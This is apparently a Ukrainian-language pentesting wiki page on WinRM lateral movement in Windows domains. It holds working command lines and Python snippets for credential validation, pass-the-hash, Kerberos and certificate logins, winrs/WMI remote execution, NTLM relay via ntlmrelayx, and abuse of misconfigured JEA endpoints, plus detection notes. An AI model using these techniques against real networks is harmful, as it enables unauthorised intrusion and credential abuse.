# WinRM

{{#include ../../banners/hacktricks-training.md}}

WinRM — один із найзручніших засобів **горизонтального переміщення** у середовищах Windows, оскільки він надає віддалену оболонку через **WS-Man/HTTP(S)** без потреби в хитрощах зі створенням служби SMB. Якщо на цілі відкрито **5985/5986** і вашому обліковому запису дозволено використовувати віддалене керування, часто можна дуже швидко перейти від «дійсних облікових даних» до «інтерактивної оболонки».

Про **перерахування протоколів/служб**, прослуховувачі, увімкнення WinRM, `Invoke-Command` і типове використання клієнтів дивіться:

{{#ref}}
../../network-services-pentesting/5985-5986-pentesting-winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="why-operators-like-winrm"></span>Чому оператори обирають WinRM

- Використовує **HTTP/HTTPS** замість SMB/RPC, тому часто працює там, де заблоковано виконання команд у стилі PsExec.
- З **Kerberos** не потрібно надсилати на ціль облікові дані, які можна повторно використати.
- Добре працює з інструментами для **Windows**, **Linux** і **Python** (`winrs`, `evil-winrm`, `pypsrp`, `netexec`).
- Інтерактивний шлях віддаленого керування PowerShell запускає на цілі **`wsmprovhost.exe`** у контексті автентифікованого користувача, що з операційного погляду відрізняється від виконання через службу.

## <span class="translation-source-anchor" id="access-model-and-prerequisites"></span>Модель доступу та передумови

На практиці успішне горизонтальне переміщення через WinRM залежить від **трьох** чинників:

1. На цілі налаштовано **прослуховувач WinRM** (`5985`/`5986`) і правила брандмауера, що дозволяють доступ.
2. Обліковий запис може **автентифікуватися** на кінцевій точці.
3. Обліковому запису дозволено **відкривати сеанс віддаленого керування**.

Поширені способи отримати такий доступ:

- **Локальний адміністратор** на цілі.
- Членство в групі **Remote Management Users** у новіших системах або **WinRMRemoteWMIUsers__** у системах/компонентах, які досі враховують цю групу.
- Явно делеговані права на віддалене керування через дескриптори безпеки локальної системи / зміни ACL віддаленого керування PowerShell.

Якщо ви вже маєте контроль над системою з правами адміністратора, пам’ятайте, що можна також **делегувати доступ до WinRM без повного членства в групі адміністраторів** , використовуючи описані тут методи:

{{#ref}}
../active-directory-methodology/security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="authentication-gotchas-that-matter-during-lateral-movement"></span>Нюанси автентифікації, важливі під час горизонтального переміщення

- **Для Kerberos потрібне ім’я хоста/FQDN**. Якщо підключитися за IP-адресою, клієнт зазвичай переходить на **NTLM/Negotiate**.
- У випадках із **робочими групами** або на межі доменів із різними довірчими відносинами для NTLM зазвичай потрібен або **HTTPS** , або додавання цілі до списку **TrustedHosts** на клієнті.
- Під час використання **локальних облікових записів** через Negotiate у робочій групі віддалені обмеження UAC можуть перешкоджати доступу, якщо не використовувати вбудований обліковий запис Адміністратора або не встановити `LocalAccountTokenFilterPolicy=1`.
- За замовчуванням для віддаленого керування PowerShell використовується **`HTTP/<host>` SPN**. У середовищах, де `HTTP/<host>` уже зареєстровано за іншим обліковим записом служби, автентифікація Kerberos у WinRM може завершитися помилкою `0x80090322`; використайте SPN із зазначеним портом або перейдіть на **`WSMAN/<host>`** , якщо цей SPN існує.<sup>[[3]](#references)</sup>

Якщо під час password spraying ви отримали дійсні облікові дані, перевірка їх через WinRM часто є найшвидшим способом з’ясувати, чи дають вони змогу отримати shell:

{{#ref}}
../active-directory-methodology/password-spraying.md
{{#endref}}

## <span class="translation-source-anchor" id="linux-to-windows-lateral-movement"></span>Латеральне переміщення з Linux до Windows

### <span class="translation-source-anchor" id="netexec--crackmapexec-for-validation-and-one-shot-execution"></span>NetExec / CrackMapExec для перевірки та одноразового виконання

```bash
# Validate creds and execute a simple command
netexec winrm <HOST_FQDN> -u <USER> -p '<PASSWORD>' -x "whoami /all"

# Pass-the-Hash
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -x "hostname"

# PowerShell command instead of cmd.exe
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -X '$PSVersionTable'
```

### <span class="translation-source-anchor" id="evil-winrm-for-interactive-shells"></span>Evil-WinRM для інтерактивних shell-сеансів

`evil-winrm` і далі залишається найзручнішим інтерактивним варіантом із Linux, оскільки підтримує **паролі**, **NT-хеші**, **квитки Kerberos**, **клієнтські сертифікати**, передавання файлів і завантаження PowerShell/.NET у пам’ять.

```bash
# Password
evil-winrm -i <HOST_FQDN> -u <USER> -p '<PASSWORD>'

# Pass-the-Hash
evil-winrm -i <HOST_FQDN> -u <USER> -H <NTHASH>

# Kerberos using an existing ccache/kirbi
export KRB5CCNAME=./user.ccache
evil-winrm -i <HOST_FQDN> -r <REALM.LOCAL>
```

### <span class="translation-source-anchor" id="kerberos-spn-edge-case-http-vs-wsman"></span>Особливий випадок із Kerberos SPN: `HTTP` проти `WSMAN`

Якщо стандартний SPN **`HTTP/<host>`** спричиняє збої Kerberos, спробуйте натомість запросити/використати квиток **`WSMAN/<host>`** . Таке трапляється в середовищах із посиленим захистом або незвичною конфігурацією, де `HTTP/<host>` уже прив’язано до іншого облікового запису служби.<sup>[[3]](#references)</sup>

```bash
# Example: use a WSMAN ticket instead of the default HTTP SPN
export KRB5CCNAME=administrator@WSMAN_srv01.domain.local@DOMAIN.LOCAL.ccache
evil-winrm -i srv01.domain.local -r DOMAIN.LOCAL --spn WSMAN
```

Це також корисно після зловживання **RBCD / S4U** , коли ви спеціально підробили або запросили квиток служби **WSMAN** , а не загальний квиток `HTTP`.

### <span class="translation-source-anchor" id="certificate-based-authentication"></span>Автентифікація на основі сертифікатів

WinRM також підтримує **автентифікацію за клієнтським сертифікатом**, але сертифікат має бути зіставлений на цільовому вузлі з **локальним обліковим записом**. З погляду наступальних дій це важливо, коли:

- ви викрали/експортували дійсний клієнтський сертифікат і закритий ключ, уже зіставлені для WinRM;
- ви зловжили **AD CS / Pass-the-Certificate** , щоб отримати сертифікат для суб’єкта, а потім перейти до іншого способу автентифікації;
- ви працюєте в середовищах, де навмисно уникають віддаленого доступу на основі пароля.

```bash
evil-winrm -i <HOST_FQDN> -S -c user.crt -k user.key
```

Автентифікація WinRM за клієнтським сертифікатом трапляється значно рідше, ніж автентифікація за паролем/хешем/Kerberos, але якщо вона доступна, то може забезпечити **латеральне переміщення без пароля** , яке зберігається після зміни пароля.

### <span class="translation-source-anchor" id="python--automation-with-pypsrp"></span>Python / автоматизація за допомогою `pypsrp`

Якщо вам потрібна автоматизація, а не shell оператора, `pypsrp` дає змогу працювати з WinRM/PSRP із Python і підтримує **NTLM**, **автентифікацію за сертифікатом**, **Kerberos** і **CredSSP** .<sup>[[2]](#references)</sup>

```python
from pypsrp.client import Client

client = Client(
    "srv01.domain.local",
    username="DOMAIN\\user",
    password="Password123!",
    ssl=False,
)
stdout, stderr, rc = client.execute_cmd("whoami /all")
print(stdout, stderr, rc)
```


Якщо вам потрібен точніший контроль, ніж дає високорівнева обгортка `Client`, низькорівневі API `WSMan` + `RunspacePool` стануть у пригоді для розв’язання двох поширених завдань оператора:

- примусово використовувати **`WSMAN`** як службу/SPN Kerberos замість стандартного очікування `HTTP`, на яке покладається багато клієнтів PowerShell;
- підключатися до **нестандартної кінцевої точки PSRP** , наприклад до **JEA** / власної конфігурації сеансу, замість `Microsoft.PowerShell`.

```python
from pypsrp.wsman import WSMan
from pypsrp.powershell import PowerShell, RunspacePool

wsman = WSMan(
    "srv01.domain.local",
    auth="kerberos",
    ssl=False,
    negotiate_service="WSMAN",
)

with wsman, RunspacePool(wsman, configuration_name="MyJEAEndpoint") as pool, PowerShell(pool) as ps:
    ps.add_script("whoami; Get-Command")
    output = ps.invoke()
    print(output)
```

### <span class="translation-source-anchor" id="custom-psrp-endpoints-and-jea-matter-during-lateral-movement"></span>Власні кінцеві точки PSRP і JEA важливі під час латерального переміщення

Успішна автентифікація WinRM **не** завжди означає, що ви потрапите до стандартної необмеженої кінцевої точки `Microsoft.PowerShell`. У зрілих середовищах можуть бути доступні **власні конфігурації сеансів** або кінцеві точки **JEA** із власними ACL і поведінкою запуску від імені іншого користувача.<sup>[[1]](#references)</sup>

Якщо ви вже маєте можливість виконувати код на хості Windows і хочете з’ясувати, які інтерфейси віддаленого керування доступні, перелічіть зареєстровані кінцеві точки:

```powershell
Get-PSSessionConfiguration | Select-Object Name, Permission
```

Якщо є корисна кінцева точка, вкажіть її явно замість стандартної оболонки:

```powershell
Enter-PSSession -ComputerName srv01.domain.local -ConfigurationName MyJEAEndpoint
```

Практичні наслідки для наступальних дій:

- Навіть **обмеженої** кінцевої точки може бути достатньо для горизонтального переміщення, якщо вона надає саме ті командлети/функції для керування службами, доступу до файлів, створення процесів або довільного виконання команд .NET / зовнішніх команд.
- Особливо цінною є **неправильно налаштована JEA** -роль, якщо вона надає небезпечні команди, як-от `Start-Process`, широкі шаблони з підстановками, доступні для запису провайдери або власні проксі-функції, що дають змогу обійти передбачені обмеження.
- Кінцеві точки, що використовують **віртуальні облікові записи RunAs** або **gMSA** , змінюють ефективний контекст безпеки команд, які ви запускаєте. Зокрема, кінцева точка на основі gMSA може забезпечити **мережеву ідентичність на другому переході** , навіть коли звичайний сеанс WinRM зіткнувся б із класичною проблемою делегування.

Для власної обмеженої кінцевої точки окремо перевірте ефективні дозволи на команди та сценарії: сам по собі короткий список `Get-Command` не доводить, що наявний `.ps1` не можна запустити. [Можливості ролей JEA](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities) явно визначають, які шляхи до сценаріїв можна викликати; інші власні кінцеві точки можуть застосовувати інші правила сеансу. Якщо дозволений сценарій використовує збережений об’єкт `SecureString`, щоб створити облікові дані для іншого хоста, блок даних, створений без явного ключа, використовує [Windows DPAPI](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) і для розшифрування зазвичай потребує контексту користувача та комп’ютера, які його захистили. Перш ніж вважати доступний для запису вихідний файл або скопійований блок даних шляхом підвищення привілеїв між хостами, перевірте ACL сценарію, дозволені способи його виклику, ідентичність RunAs і права облікових даних для подальших операцій. Не виводьте захищене значення під час пасивного переліку.

Для власної функції JEA, що приймає шлях до файлу, перевірте разом ACL зареєстрованої кінцевої точки, зіставлені можливості ролі та ефективну ідентичність RunAs. Викликач може працювати в режимі `NoLanguage`, тоді як тіло функції виконується в системному режимі мови за замовчуванням; віртуальний обліковий запис також може мати права локального адміністратора. Якщо функція перевіряє дозволений каталог за необробленим рядковим префіксом, а потім читає переданий шлях, компоненти `..` можуть вести за межі цього каталогу. Межа визначається фактичним шляхом, розв’язаним у контексті ідентичності функції, а не режимом мови викликувача чи видимим префіксом. Перш ніж вважати читабельний файл `.psrc` або `.pssc` свідченням привілейованого читання файлів, перевірте доступну функцію та її перевірку кінцевого шляху. Див. рекомендації Microsoft щодо [можливостей ролей JEA](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities) і [міркувань безпеки](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations).

## <span class="translation-source-anchor" id="windows-native-winrm-lateral-movement"></span>Горизонтальне переміщення через WinRM власними засобами Windows

### `winrs.exe`

`winrs.exe` входить до складу системи й корисний, коли потрібне **виконання команд через WinRM власними засобами Windows** без відкриття інтерактивного сеансу віддаленого керування PowerShell:

```cmd
winrs -r:srv01.domain.local cmd /c whoami
winrs -r:https://srv01.domain.local:5986 -u:DOMAIN\\user -p:Password123! hostname
```

На практиці легко забути про два важливі прапорці:

- Параметр `/noprofile` часто потрібен, коли віддалений суб’єкт безпеки **не** є локальним адміністратором.
- Параметр `/allowdelegate` дає змогу віддаленій оболонці використовувати ваші облікові дані для доступу до **третього хоста** (наприклад, коли команді потрібен доступ до `\\fileserver\share`).

```cmd
winrs -r:srv01.domain.local /noprofile cmd /c set
winrs -r:srv01.domain.local /allowdelegate cmd /c dir \\fileserver.domain.local\share
```

З операційного погляду, `winrs.exe` зазвичай створює віддалений ланцюжок процесів, подібний до такого:

```text
svchost.exe (DcomLaunch) -> winrshost.exe -> cmd.exe /c <command>
```

Про це варто пам’ятати, оскільки такий спосіб відрізняється від виконання через службу та інтерактивних сеансів PSRP.

### <span class="translation-source-anchor" id="winrmcmd--ws-man-com-instead-of-powershell-remoting"></span>`winrm.cmd` / WS-Man COM замість віддаленого керування PowerShell

Також можна виконувати команди через **транспорт WinRM** без `Enter-PSSession`, викликаючи класи WMI через WS-Man. Транспортом залишається WinRM, а примітивом віддаленого виконання стає **WMI `Win32_Process.Create`**:

```cmd
winrm invoke Create wmicimv2/Win32_Process @{CommandLine="cmd.exe /c whoami > C:\\Windows\\Temp\\who.txt"} -r:srv01.domain.local
```

Цей підхід корисний, коли:

- Ведеться ретельний моніторинг журналювання PowerShell.
- Вам потрібен **транспорт WinRM** , але не класичний сценарій віддаленого керування PS.
- Ви створюєте власні інструменти для об’єкта COM **`WSMan.Automation`** або користуєтеся ними.

## <span class="translation-source-anchor" id="ntlm-relay-to-winrm-ws-man"></span>Ретрансляція NTLM на WinRM (WS-Man)

Коли ретрансляцію SMB блокує підписування, а ретрансляцію LDAP обмежено, **WS-Man/WinRM** усе ще може бути привабливою ціллю для ретрансляції. Сучасний `ntlmrelayx.py` містить **сервери ретрансляції WinRM** і може ретранслювати запити до цілей **`wsman://`** або **`winrms://`** .

```bash
# Relay to HTTP WinRM
ntlmrelayx.py -t wsman://srv01.domain.local --no-smb-server -smb2support

# Relay to HTTPS WinRM
ntlmrelayx.py -t winrms://srv01.domain.local --no-smb-server -smb2support
```

Два практичні зауваження:

- Ретрансляція найкорисніша, коли ціль приймає **NTLM** , а ретрансльований суб’єкт має право використовувати WinRM.
- У найновішому коді Impacket спеціально обробляються запити **`WSMANIDENTIFY: unauthenticated`** , щоб проби на зразок `Test-WSMan` не переривали процес ретрансляції.

Щоб розібратися з обмеженнями переходу між вузлами після встановлення першого сеансу WinRM, перевірте:

{{#ref}}
../active-directory-methodology/kerberos-double-hop-problem.md
{{#endref}}

## <span class="translation-source-anchor" id="opsec-and-detection-notes"></span>Зауваження щодо OPSEC і виявлення

- **Інтерактивне віддалене керування PowerShell** зазвичай запускає на цільовому комп’ютері **`wsmprovhost.exe`** .
- **`winrs.exe`** зазвичай запускає **`winrshost.exe`** , а потім запитаний дочірній процес.
- Кінцеві точки **JEA** з власною конфігурацією можуть виконувати дії від імені віртуальних облікових записів **`WinRM_VA_*`** або налаштованого облікового запису **gMSA**. Через це телеметрія та поведінка під час переходу на другий вузол відрізняються від звичайної оболонки в контексті користувача.<sup>[[1]](#references)</sup>
- Очікуйте телеметрію **мережевого входу** , події служби WinRM і журналювання PowerShell — операційних подій і блоків сценаріїв, якщо ви використовуєте PSRP, а не звичайний `cmd.exe`.
- Якщо потрібна лише одна команда, `winrs.exe` або одноразове виконання через WinRM може бути менш помітним, ніж тривалий інтерактивний сеанс віддаленого керування.
- Якщо доступний Kerberos, віддавайте перевагу **FQDN + Kerberos** , а не IP-адресі + NTLM, щоб зменшити проблеми з довірою та уникнути незручних змін `TrustedHosts` на боці клієнта.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Microsoft: міркування щодо безпеки JEA](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations?view=powershell-7.6)
- [2] [Файл README pypsrp](https://github.com/jborean93/pypsrp)
- [3] [Microsoft: помилка `0x80090322` під час підключення PowerShell до віддаленого сервера через WinRM](https://learn.microsoft.com/en-us/troubleshoot/windows-server/system-management-components/error-0x80090322-when-connecting-powershell-to-remote-server-via-winrm)


{{#include ../../banners/hacktricks-training.md}}
